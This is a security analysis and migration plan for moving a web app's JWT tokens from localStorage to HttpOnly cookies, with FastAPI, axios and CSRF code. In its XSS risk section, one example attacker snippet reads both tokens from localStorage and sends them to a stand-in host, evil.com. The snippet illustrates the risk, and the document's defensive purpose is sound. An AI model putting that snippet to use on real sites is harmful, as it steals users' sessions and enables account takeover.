# Token Storage Security Analysis

## Current Implementation

The frontend currently stores JWT tokens in `localStorage`:

```typescript
// frontend/src/services/authService.ts
localStorage.setItem(TOKEN_KEYS.ACCESS_TOKEN, tokens.access_token);
localStorage.setItem(TOKEN_KEYS.REFRESH_TOKEN, tokens.refresh_token);
```

## Security Risks of localStorage

### 1. XSS Vulnerability (Critical)
Any successful Cross-Site Scripting (XSS) attack can access localStorage and steal tokens:

```javascript
// Attacker script can easily extract tokens
const accessToken = localStorage.getItem('access_token');
const refreshToken = localStorage.getItem('refresh_token');
// Send to attacker's server
fetch('https://evil.com/steal', { body: JSON.stringify({ accessToken, refreshToken }) });
```

**Impact**: Complete account takeover - attacker gains authenticated access with victim's identity.

### 2. No Automatic Expiry Enforcement
localStorage has no built-in expiry mechanism. If token refresh fails, stale tokens remain until explicitly removed.

### 3. Browser Extension Access
Browser extensions with broad permissions can read localStorage, creating potential attack vectors.

### 4. Shared Computer Risk
Tokens persist in localStorage until logout, making shared computers a risk factor.

## Recommended Migration: HttpOnly Cookies

### Why HttpOnly Cookies are More Secure

| Aspect | localStorage | HttpOnly Cookie |
|--------|--------------|-----------------|
| XSS Access | JavaScript can read | JavaScript cannot read |
| CSRF Protection | N/A | Requires SameSite + token |
| Automatic Expiry | Manual only | Server-controlled |
| Transport Security | Manual header | Automatic with Secure flag |

### Migration Plan

#### Phase 1: Backend Changes

1. **Modify `/auth/login` endpoint** to set HttpOnly cookies:

```python
# backend/app/api/v1/endpoints/auth.py
from fastapi import Response

@router.post("/login")
async def login(credentials: LoginRequest, response: Response):
    tokens = await auth_service.authenticate(credentials)
    
    response.set_cookie(
        key="access_token",
        value=tokens.access_token,
        httponly=True,
        secure=True,  # HTTPS only
        samesite="lax",  # CSRF protection
        max_age=1800,  # 30 minutes
        path="/api"
    )
    response.set_cookie(
        key="refresh_token", 
        value=tokens.refresh_token,
        httponly=True,
        secure=True,
        samesite="lax",
        max_age=604800,  # 7 days
        path="/api/v1/auth/refresh"  # Only sent to refresh endpoint
    )
    
    return {"message": "Login successful"}
```

2. **Modify `/auth/refresh` endpoint** to read from cookies:

```python
@router.post("/refresh")
async def refresh_token(request: Request, response: Response):
    refresh_token = request.cookies.get("refresh_token")
    if not refresh_token:
        raise HTTPException(status_code=401, detail="Refresh token missing")
    
    new_access = await auth_service.refresh_access_token(refresh_token)
    
    response.set_cookie(
        key="access_token",
        value=new_access,
        httponly=True,
        secure=True,
        samesite="lax",
        max_age=1800,
        path="/api"
    )
    
    return {"message": "Token refreshed"}
```

3. **Update auth dependency** to read from cookies:

```python
# backend/app/auth/dependencies.py
async def get_current_user(request: Request):
    token = request.cookies.get("access_token")
    if not token:
        # Fallback to Authorization header for API clients
        auth_header = request.headers.get("Authorization")
        if auth_header and auth_header.startswith("Bearer "):
            token = auth_header.split(" ")[1]
    
    if not token:
        raise HTTPException(status_code=401, detail="Not authenticated")
    
    return await validate_token(token)
```

4. **Add CSRF protection**:

```python
# backend/app/core/csrf.py
from secrets import token_urlsafe

def generate_csrf_token() -> str:
    return token_urlsafe(32)

# Include in login response body (not cookie)
# Frontend stores in memory/state and sends in X-CSRF-Token header
```

#### Phase 2: Frontend Changes

1. **Remove localStorage token handling**:

```typescript
// frontend/src/services/authService.ts
export const authService = {
  login: async (credentials: LoginRequest) => {
    // Cookie set automatically by browser
    await api.post("/auth/login", credentials);
  },
  
  logout: async () => {
    await api.post("/auth/logout");
    // Backend clears cookies
  },
  
  // No more getToken/setToken methods needed
};
```

2. **Update axios interceptor**:

```typescript
// frontend/src/lib/api.ts
const api = axios.create({
  baseURL: API_URL,
  withCredentials: true,  // Send cookies with requests
  headers: {
    "Content-Type": "application/json",
  },
});

// Remove request interceptor that adds Authorization header
// Cookie sent automatically

// Update 401 handler
api.interceptors.response.use(
  (response) => response,
  async (error) => {
    if (error.response?.status === 401 && !error.config._retry) {
      error.config._retry = true;
      
      try {
        await api.post("/auth/refresh");
        return api(error.config);
      } catch {
        window.location.href = "/login";
      }
    }
    return Promise.reject(error);
  }
);
```

3. **Handle CSRF token**:

```typescript
// Store CSRF token from login response in memory
let csrfToken: string | null = null;

api.interceptors.request.use((config) => {
  if (csrfToken && config.method !== 'get') {
    config.headers['X-CSRF-Token'] = csrfToken;
  }
  return config;
});
```

#### Phase 3: Testing & Rollout

1. **Feature flag approach**:
   - Add `USE_COOKIE_AUTH` environment variable
   - Support both methods during transition
   - Gradual rollout with monitoring

2. **Testing checklist**:
   - [ ] Login sets HttpOnly cookies correctly
   - [ ] Token refresh works via cookies
   - [ ] CSRF protection blocks cross-site requests
   - [ ] Logout clears cookies
   - [ ] Session restoration works on page reload
   - [ ] API clients can still use Bearer token

### CORS Configuration

Ensure backend CORS allows credentials:

```python
# backend/app/main.py
app.add_middleware(
    CORSMiddleware,
    allow_origins=["http://localhost:3000", "https://yourdomain.com"],
    allow_credentials=True,  # Required for cookies
    allow_methods=["*"],
    allow_headers=["*"],
)
```

## Interim Mitigations (Current Implementation)

While using localStorage, these measures reduce risk:

1. **Content Security Policy (CSP)**: Prevents inline scripts
2. **Input sanitization**: React's JSX escaping helps
3. **Short token expiry**: 30-minute access tokens limit window
4. **Refresh token rotation**: New refresh token on each use (requires backend change)
5. **Token binding**: Associate tokens with device fingerprint

## Conclusion

The current localStorage implementation is functional but carries XSS risk. Migrating to HttpOnly cookies is recommended for production deployment. The migration can be done incrementally with backward compatibility maintained during transition.

**Priority**: High for production deployment  
**Effort**: ~2-3 days backend + frontend changes  
**Risk if not addressed**: Token theft via XSS leading to account compromise
